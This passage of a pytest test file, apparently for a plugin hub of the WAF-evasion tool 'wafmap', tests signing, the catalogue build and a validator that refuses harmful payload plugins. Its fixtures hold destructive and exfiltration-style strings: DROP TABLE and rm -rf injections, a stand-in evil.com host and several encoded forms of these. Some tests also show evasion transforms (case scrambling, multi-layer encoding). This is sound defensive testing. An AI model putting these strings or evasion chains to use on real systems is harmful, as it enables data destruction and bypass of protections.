    ahead = int(when.timestamp()) + 86400  # signed once with a clock a day fast
    index = sign.sign(site, key, when, previous_sequence=ahead, commit="a" * 40)
    assert index["sequence"] == ahead + 1 and index["hub_commit"] == "a" * 40


@pytest.mark.parametrize("ranges", [["0.0.0.0/0"], ["10.0.0.0/8"], ["192.0.2.0/24"], ["104.16.0.0/13"] * 2001])
def test_ip_range_updates_refuse_ranges_wafmap_would_refuse(ranges):
    text = 'name: X\nversion: "1.0.0"\n'
    with pytest.raises(ValueError, match="would refuse"):
        update_ip_ranges.apply(text, "https://example.org/ips", ranges, "2026-12-14")


def test_ip_range_updates_refuse_hand_written_ranges():
    text = 'name: X\nversion: "1.0.0"\nip_ranges:\n  - "104.16.0.0/13"\n'
    with pytest.raises(ValueError, match="written by hand"):
        update_ip_ranges.apply(text, "https://example.org/ips", ["104.24.0.0/14"], "2026-12-14")


def test_community_vendor_plugins_cant_use_regular_expressions(tmp_path, capsys):
    text = VENDOR + 'references: ["https://docs.some-cdn.example/h"]\ntype: cdn\npatterns:\n  - header: x-some\n' \
                    '    regex: "^edge"\n'
    errors, out = errors_for(tmp_path, capsys, {"plugins/alice/some-cdn.yaml": text})
    assert errors >= 1 and "can't use regular expressions" in out


def _catalogue_cards(page):
    cards = re.findall(r'<li class="card" data-kind="(\w+)" data-group="([\w-]+)" data-source="(\w+)" '
                       r'data-added="(\d+)"[^>]*>\s*<a href="/plugins/[^"]+">\s*<span '
                       r'class="card-name[^"]*">(.+?)</span>', page)
    return [(*rest, name.replace("<wbr>", "")) for *rest, name in cards]


def test_catalogue_groups_every_plugin(tmp_path):
    vendor = VENDOR + 'references: ["https://docs.some-cdn.example/headers"]\ntype: waf\n' \
                      'patterns:\n  - header: x-some\n'
    root = repo(tmp_path / "r", {
        "plugins/alice/some-cdn.yaml": vendor,
        "plugins/alice/sample-plugin.yaml": plugin(),                              # not in the map: "other"
        "plugins/alice/sql-thing.yaml": plugin(id="sql-thing", name="SQL_INJECTION"),  # mapped by name
        "plugins/alice/own-family.yaml": plugin(id="own-family", name="OWN_FAMILY", family="client-side"),
        "plugins/alice/bad-family.yaml": plugin(id="bad-family", name="BAD_FAMILY", family="nonsense"),
    })
    build.build(root, tmp_path / "site")
    page = (tmp_path / "site" / "index.html").read_text(encoding="utf-8")
    cards = {name: (kind, group, source) for kind, group, source, _, name in _catalogue_cards(page)}
    assert cards == {"Some CDN (Edge)": ("vendor", "waf", "community"), "HUB_SAMPLE": ("attack", "other", "community"),
                     "SQL_INJECTION": ("attack", "injection", "community"),
                     "OWN_FAMILY": ("attack", "client-side", "community"),
                     "BAD_FAMILY": ("attack", "other", "community")}
    for heading in ("Injection", "Client-side", "Other attacks", "WAF"):
        assert f'>{heading} <span class="n" data-count>' in page
    # Without JavaScript nothing is hidden: no card, group or "Show all" is hidden by the page itself.
    assert '<li class="card" hidden' not in page and 'class="group" hidden' not in page
    assert 'id="filters" aria-label="Filters" hidden' in page  # the filters only appear with JavaScript
    assert "<script" not in page.replace('<script src="/app.js" defer></script>', "")
    index = json.loads((tmp_path / "site" / "index.json").read_text(encoding="utf-8"))
    assert not any("family" in entry or "group" in entry or "added" in entry for entry in index["plugins"])


def test_catalogue_family_is_checked(tmp_path):
    root = repo(tmp_path, {"plugins/alice/sample-plugin.yaml": plugin(family="nonsense")})
    assert run_check(root).errors == 1
    root = repo(tmp_path / "ok", {"plugins/alice/sample-plugin.yaml": plugin(family="evasion")})
    assert run_check(root).errors == 0


def test_catalogue_dates_come_from_git(tmp_path):
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin()})
    env = {"GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@example.com", "GIT_COMMITTER_NAME": "t",
           "GIT_COMMITTER_EMAIL": "t@example.com", "GIT_AUTHOR_DATE": "2026-12-01T10:00:00Z",
           "GIT_COMMITTER_DATE": "2026-12-01T10:00:00Z", "PATH": os.environ["PATH"], "HOME": str(tmp_path)}
    git = lambda *a: subprocess.run(["git", *a], cwd=root, env=env, check=True, capture_output=True)  # noqa: E731
    git("init", "-q")
    git("add", "-A")
    git("commit", "-qm", "first")
    (root / "plugins/alice/sample-plugin.yaml").write_text(plugin().replace("1.0.0", "1.0.1"), encoding="utf-8")
    (root / "plugins/alice/later.yaml").write_text(plugin(id="later", name="LATER"), encoding="utf-8")
    env["GIT_AUTHOR_DATE"] = env["GIT_COMMITTER_DATE"] = "2026-12-10T10:00:00Z"
    git("add", "-A")
    git("commit", "-qm", "second")
    build.build(root, tmp_path / "a")
    build.build(root, tmp_path / "b")
    page = (tmp_path / "a" / "index.html").read_text(encoding="utf-8")
    assert page == (tmp_path / "b" / "index.html").read_text(encoding="utf-8")
    added = {name: int(t) for _, _, _, t, name in _catalogue_cards(page)}
    # An edit doesn't make a plugin new: the date is when its file first appeared.
    assert added == {"HUB_SAMPLE": 1796119200, "LATER": 1796896800}
    assert 'Added 10 Dec 2026: <a href="/plugins/alice/later">LATER</a>.' in page
    assert "Added 1 Dec 2026" in page


def test_catalogue_without_git_has_no_dates(tmp_path):
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    page = (tmp_path / "site" / "index.html").read_text(encoding="utf-8")
    assert 'data-added="0"' in page and 'class="banner"' not in page and "Added " not in page


def test_catalogue_names_wrap_only_after_underscores(tmp_path):
    root = repo(tmp_path / "r", {"plugins/alice/sample-plugin.yaml": plugin(name="HTTP_RESPONSE_SPLITTING")})
    build.build(root, tmp_path / "site")
    page = (tmp_path / "site" / "index.html").read_text(encoding="utf-8")
    assert "HTTP_<wbr>RESPONSE_<wbr>SPLITTING" in page
    detail = (tmp_path / "site" / "plugins" / "alice" / "sample-plugin.html").read_text(encoding="utf-8")
    assert "<h1>HTTP_<wbr>RESPONSE_<wbr>SPLITTING</h1>" in detail and "data-copy" in detail
    assert "overflow-wrap: anywhere" not in (ROOT / "site_src" / "styles.css").read_text(encoding="utf-8").split(
        ".card-name {", 1)[1].split("}", 1)[0]


def test_catalogue_cards_only_show_what_differs(tmp_path):
    root = repo(tmp_path / "r", {"plugins/wafmap/sample-plugin.yaml": plugin(author="wafmap"),
                                 "plugins/alice/newer.yaml": plugin(id="newer", name="NEWER").replace(
                                     'version: "1.0.0"', 'version: "1.2.0"')})
    build.build(root, tmp_path / "site")
    page = (tmp_path / "site" / "index.html").read_text(encoding="utf-8")
    assert "v1.0.0" not in page and "Official, by wafmap" not in page
    assert "<span>v1.2.0</span>" in page and "Community, by alice" in page


def test_catalogue_show_all_needs_more_than_two_hidden(tmp_path):
    files = {f"plugins/alice/p{i}.yaml": plugin(id=f"p{i}", name=f"SQL_INJECTION_{i}", family="injection")
             for i in range(8)}
    build.build(repo(tmp_path / "a", files), tmp_path / "eight")
    assert "Show all" not in (tmp_path / "eight" / "index.html").read_text(encoding="utf-8")
    files["plugins/alice/p8.yaml"] = plugin(id="p8", name="SQL_INJECTION_8", family="injection")
    build.build(repo(tmp_path / "b", files), tmp_path / "nine")
    assert "Show all 9 Injection" in (tmp_path / "nine" / "index.html").read_text(encoding="utf-8")


# ---- Technique plugins (wafmap 1.4.0, signatures --evasion) ----

TECHNIQUE = """schema_version: "1"
id: {id}
version: "1.0.0"
author: {author}
license: Apache-2.0
references: ["https://owasp.org/x"]
min_wafmap_version: "1.4.0"
name: {name}
description: A test technique.
family: syntax
applies_to:
  categories: [HUB_SAMPLE]
variants:
  - id: one
    description: Upper case
    transforms:
      - case: upper
"""


def technique(id="sample-technique", author="alice", name="HUB_TECHNIQUE", **replace):
    text = TECHNIQUE.format(id=id, author=author, name=name)
    for key, value in replace.items():
        line = f"{key}: {value}" if value is not None else ""
        text = re.sub(rf"(?m)^{key}:.*(\n  .*)*$", lambda _m: line, text)
    return text


def test_a_good_technique_passes_and_is_its_own_kind(tmp_path):
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(),
                           "plugins/alice/sample-plugin.yaml": plugin(),
                           # a technique may share a name with an attack category: separate name spaces
                           "plugins/alice/same-name.yaml": technique(id="same-name", name="HUB_SAMPLE")})
    assert run_check(root).errors == 0
    assert check.kind_of({"variants": []}) == "technique" and check.kind_of({"payloads": [], "variants": []}) == "attack"


@pytest.mark.parametrize("change, message", [
    ({"family": "encodings"}, "family is required for a technique plugin"),
    ({"family": None}, "family is required for a technique plugin"),
    ({"references": None}, "references are required for a technique plugin"),
    ({"min_wafmap_version": '"1.3.0"'}, "1.4.0 or later"),
    ({"applies_to": None}, "applies_to is required"),
    ({"variants": "[" + ", ".join(f"{{id: v{i}, transforms: [{{case: upper}}]}}" for i in range(21)) + "]"},
     "allows at most 20 per plugin"),
    ({"name": "'bad name'"}, "2-64 letters"),
])
def test_technique_rules(tmp_path, capsys, change, message):
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(**change)})
    assert run_check(root).errors >= 1
    assert message in capsys.readouterr().out


@pytest.mark.parametrize("pair, message", [
    ('{"OR": "; DROP TABLE users; --"}', "drops a database object"),
    ('{" ": " http://evil.com/ "}', "contacts the host 'evil.com'"),
    ('{"x": "; rm -rf / "}', "deletes files"),
    ('{"x": "a\\u202eb"}', "control or invisible characters"),
])
def test_replacement_text_gets_the_payload_rules(tmp_path, capsys, pair, message):
    variants = f"\n  - id: bad\n    transforms:\n      - replace: {pair}"
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(variants=variants)})
    assert run_check(root).errors >= 1
    assert message in capsys.readouterr().out


def test_replacements_are_checked_inside_the_payloads_they_change(tmp_path, capsys):
    # Neither the payload nor the replacement is harmful alone; together they drop a table.
    variants = "\n  - id: joins\n    transforms:\n      - replace: {\"'\": \"'; DROP\"}"
    files = {"plugins/alice/sample-plugin.yaml": plugin(payload="' TABLE users --"),
             "plugins/alice/sample-technique.yaml": technique(variants=variants)}
    assert run_check(repo(tmp_path / "a", files)).errors == 1
    assert "turns payload 'sample-plugin/one' into one that drops a database object" in capsys.readouterr().out
    # The same technique for another category never touches that payload.
    other = technique(variants=variants, applies_to="{categories: [SOMETHING_ELSE]}")
    files["plugins/alice/sample-technique.yaml"] = other
    assert run_check(repo(tmp_path / "b", files)).errors == 0


def test_an_older_validator_never_sees_technique_files(tmp_path, monkeypatch, capsys):
    seen = []
    real_run = subprocess.run

    def spy(args, **kwargs):
        seen.extend(args)
        return real_run(args, **kwargs)

    monkeypatch.setattr(check, "validator_knows_techniques", lambda: False)
    monkeypatch.setattr(check.subprocess, "run", spy)
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(),
                           "plugins/alice/sample-plugin.yaml": plugin()})
    report = check.Report()
    report.actions = False
    check.run_validator(root, report)
    assert not any("sample-technique" in str(a) for a in seen) and any("sample-plugin" in str(a) for a in seen)
    assert "1 technique plugin(s) not passed" in capsys.readouterr().out


def test_techniques_get_their_own_index_list_pages_and_downloads(tmp_path):
    root = repo(tmp_path / "r", {"plugins/wafmap/sample-technique.yaml": technique(author="wafmap"),
                                 "plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    site = tmp_path / "site"
    index = json.loads((site / "index.json").read_text(encoding="utf-8"))
    assert [e["kind"] for e in index["plugins"]] == ["attack"] and index["count"] == 1
    entry = index["techniques"][0]
    assert entry["path"] == "techniques/wafmap/sample-technique.yaml" and entry["channel"] == "official"
    assert entry["family"] == "syntax" and entry["variants"] == 1 and entry["applies_to"] == "HUB_SAMPLE"
    assert entry["source"].endswith("/blob/main/plugins/wafmap/sample-technique.yaml")
    assert (site / entry["path"]).is_file() and not (site / "plugins/wafmap/sample-technique.yaml").exists()
    page = (site / "plugins/wafmap/sample-technique.html").read_text(encoding="utf-8")
    assert "--evasion --techniques sample-technique" in page and 'href="/techniques/wafmap/sample-technique.yaml"' in page
    catalogue = (site / "index.html").read_text(encoding="utf-8")
    assert ("technique", "syntax", "official", "HUB_TECHNIQUE") in [
        (k, g, s, n) for k, g, s, _, n in _catalogue_cards(catalogue)]
    assert 'data-kind="technique"' in catalogue and "signatures --evasion" in catalogue


def test_old_clients_still_read_an_index_with_techniques(tmp_path):
    """Whatever wafmap is installed (CI pins the released one) reads the signed index and lists only
    attack and vendor plugins: a `techniques` list never breaks `plugins update` for older versions."""
    from wafmap import updates

    root = repo(tmp_path / "r", {"plugins/wafmap/sample-technique.yaml": technique(author="wafmap"),
                                 "plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    sign.new_key(tmp_path / "k.pem", b"correct horse battery")
    sign.sign(tmp_path / "site", sign.load_key(tmp_path / "k.pem", b"correct horse battery"))
    parsed = updates.parse_index((tmp_path / "site" / "index.json").read_bytes())
    # 1.2 and 1.3 list only the plugins; 1.4 also reads the techniques, from their own folder.
    assert [e.path for e in parsed.entries if not e.path.startswith("techniques/")] == ["plugins/alice/sample-plugin.yaml"]
    assert [e.path for e in parsed.entries if e.path.startswith("techniques/")] in (
        [], ["techniques/wafmap/sample-technique.yaml"])


def test_signing_checks_technique_files_too(tmp_path):
    root = repo(tmp_path / "r", {"plugins/wafmap/sample-technique.yaml": technique(author="wafmap"),
                                 "plugins/alice/sample-plugin.yaml": plugin()})
    build.build(root, tmp_path / "site")
    sign.new_key(tmp_path / "k.pem", b"correct horse battery")
    key = sign.load_key(tmp_path / "k.pem", b"correct horse battery")
    (tmp_path / "site/techniques/wafmap/sample-technique.yaml").write_text("edited\n", encoding="utf-8")
    with pytest.raises(SystemExit, match="doesn't match the index"):
        sign.sign(tmp_path / "site", key)
    build.build(root, tmp_path / "site")
    index = json.loads((tmp_path / "site" / "index.json").read_text(encoding="utf-8"))
    index["techniques"][0]["kind"] = "attack"
    (tmp_path / "site" / "index.json").write_text(json.dumps(index), encoding="utf-8")
    with pytest.raises(SystemExit, match="isn't a technique plugin"):
        sign.sign(tmp_path / "site", key)


def test_a_chain_of_replacements_is_checked_as_a_whole(tmp_path, capsys):
    # Each step alone is harmless; the second works on the first's output and completes DROP TABLE.
    variants = ("\n  - id: chained\n    transforms:\n      - replace: {\"'\": \"'; DR\"}"
                "\n      - replace: {\"DR\": \"DROP\"}")
    files = {"plugins/alice/sample-plugin.yaml": plugin(payload="' TABLE users --"),
             "plugins/alice/sample-technique.yaml": technique(variants=variants)}
    assert run_check(repo(tmp_path, files)).errors == 1
    assert "variant 'chained' turns payload 'sample-plugin/one' into one that drops a database object" in \
        capsys.readouterr().out


def test_double_encoded_replacement_text_is_decoded_first(tmp_path, capsys):
    variants = "\n  - id: hidden\n    transforms:\n      - replace: {\"x\": \"%2564rop table users\"}"
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(variants=variants)})
    assert run_check(root).errors >= 1
    assert "drops a database object" in capsys.readouterr().out


@pytest.mark.parametrize("step, message", [
    ("{rot13: {}}", "unknown transform"),
    ("{pad_body: 4096000}", "pad_body takes"),
    ("{pad_body: {bytes: 10}}", "pad_body takes"),
    ("{content_type: text/html}", "content_type must be one of"),
    ("{replace: {}}", "replace takes"),
    ("{percent_encode: {}}\n      - {replace: {\"%27\": \"x\"}}", "changes the text after encoding it"),
    ("{percent_encode: {}}\n      - {percent_u: null}", "at most one encoding"),
])
def test_the_hub_holds_transforms_to_wafmaps_rules(tmp_path, capsys, step, message):
    variants = f"\n  - id: bad\n    transforms:\n      - {step}"
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(variants=variants)})
    assert run_check(root).errors >= 1
    assert message in capsys.readouterr().out


def test_community_techniques_wait_for_a_validator_that_knows_them(tmp_path, monkeypatch, capsys):
    monkeypatch.setattr(check, "validator_knows_techniques", lambda: False)
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(),
                           "plugins/wafmap/official-technique.yaml": technique(id="official-technique",
                                                                                author="wafmap", name="OFFICIAL_T"),
                           "plugins/alice/sample-plugin.yaml": plugin()})
    report = check.Report()
    report.actions = False
    check.run_validator(root, report)
    out = capsys.readouterr().out
    assert report.errors == 1 and "plugins/alice/sample-technique.yaml: community technique plugins" in out
    assert "official-technique.yaml: community" not in out


@pytest.mark.parametrize("hidden", [
    "%u0064rop table users",                      # %u
    "&#100;rop table users",                      # an HTML character reference
    "%25252525" + "64rop table users",            # percent-encoded four times over
])
def test_replacement_text_is_decoded_every_way_a_target_might(tmp_path, capsys, hidden):
    variants = f"\n  - id: hidden\n    transforms:\n      - replace: {{\"x\": \"{hidden}\"}}"
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(variants=variants)})
    assert run_check(root).errors >= 1
    assert "drops a database object" in capsys.readouterr().out


def test_text_encoded_too_deeply_to_check_is_refused():
    assert check.text_problems("%" + "25" * 12 + "41")[0] == {"is encoded more than 10 times over, too deep to check"}


@pytest.mark.parametrize("host", [
    "http://%65vil.com/",                         # percent-encoded
    "http://&#101;vil.com/",                      # an HTML character reference
    "http://%2565vil.com/",                       # percent-encoded twice
])
def test_an_encoded_host_in_replacement_text_is_found(tmp_path, capsys, host):
    variants = f"\n  - id: hidden\n    transforms:\n      - replace: {{\" \": \" {host} \"}}"
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(variants=variants)})
    assert run_check(root).errors >= 1
    assert "contacts the host 'evil.com'" in capsys.readouterr().out


@pytest.mark.parametrize("case", ["upper", "{mode: upper}", "scrambled"])
def test_replacements_after_a_case_change_are_simulated(tmp_path, capsys, case):
    # The replace key only matches the upper-cased payload; with the case step simulated, the
    # combination is caught (with scrambled, the key matches in any letter case).
    variants = (f"\n  - id: cased\n    transforms:\n      - case: {case}"
                "\n      - replace: {\"' T\": \"'; DROP T\"}")
    files = {"plugins/alice/sample-plugin.yaml": plugin(payload="' table users --"),
             "plugins/alice/sample-technique.yaml": technique(variants=variants)}
    assert run_check(repo(tmp_path, files)).errors == 1
    assert "variant 'cased' turns payload 'sample-plugin/one' into one that drops a database object" in \
        capsys.readouterr().out


def test_the_simulated_chain_matches_wafmaps_text_changes():
    variant = {"transforms": [{"case": "alternate"}, {"replace": {"Or": "oR"}}, {"html_entities": {"form": "hex"}}]}
    assert check.apply_value_chain("' or 1", variant) == "&#x27;&#x20;oR&#x20;1"


@pytest.mark.parametrize("pairs", ['{"Or": "x", "oR": "y"}', '{"\\u00df": "x"}'])
def test_after_a_scrambled_case_replace_keys_must_be_checkable(tmp_path, capsys, pairs):
    variants = f"\n  - id: scrambled\n    transforms:\n      - case: scrambled\n      - replace: {pairs}"
    root = repo(tmp_path, {"plugins/alice/sample-technique.yaml": technique(variants=variants)})
    assert run_check(root).errors >= 1
    assert "after a scrambled case, replace keys must be ASCII" in capsys.readouterr().out
    # The same keys before the case change, or after a predictable one, are fine.
    for case in ("upper", None):
        steps = f"\n      - case: {case}" if case else ""
        ok = f"\n  - id: fine\n    transforms:{steps}\n      - replace: {pairs}"
        assert run_check(repo(tmp_path / str(case), {"plugins/alice/sample-technique.yaml":
                                                     technique(variants=ok)})).errors == 0
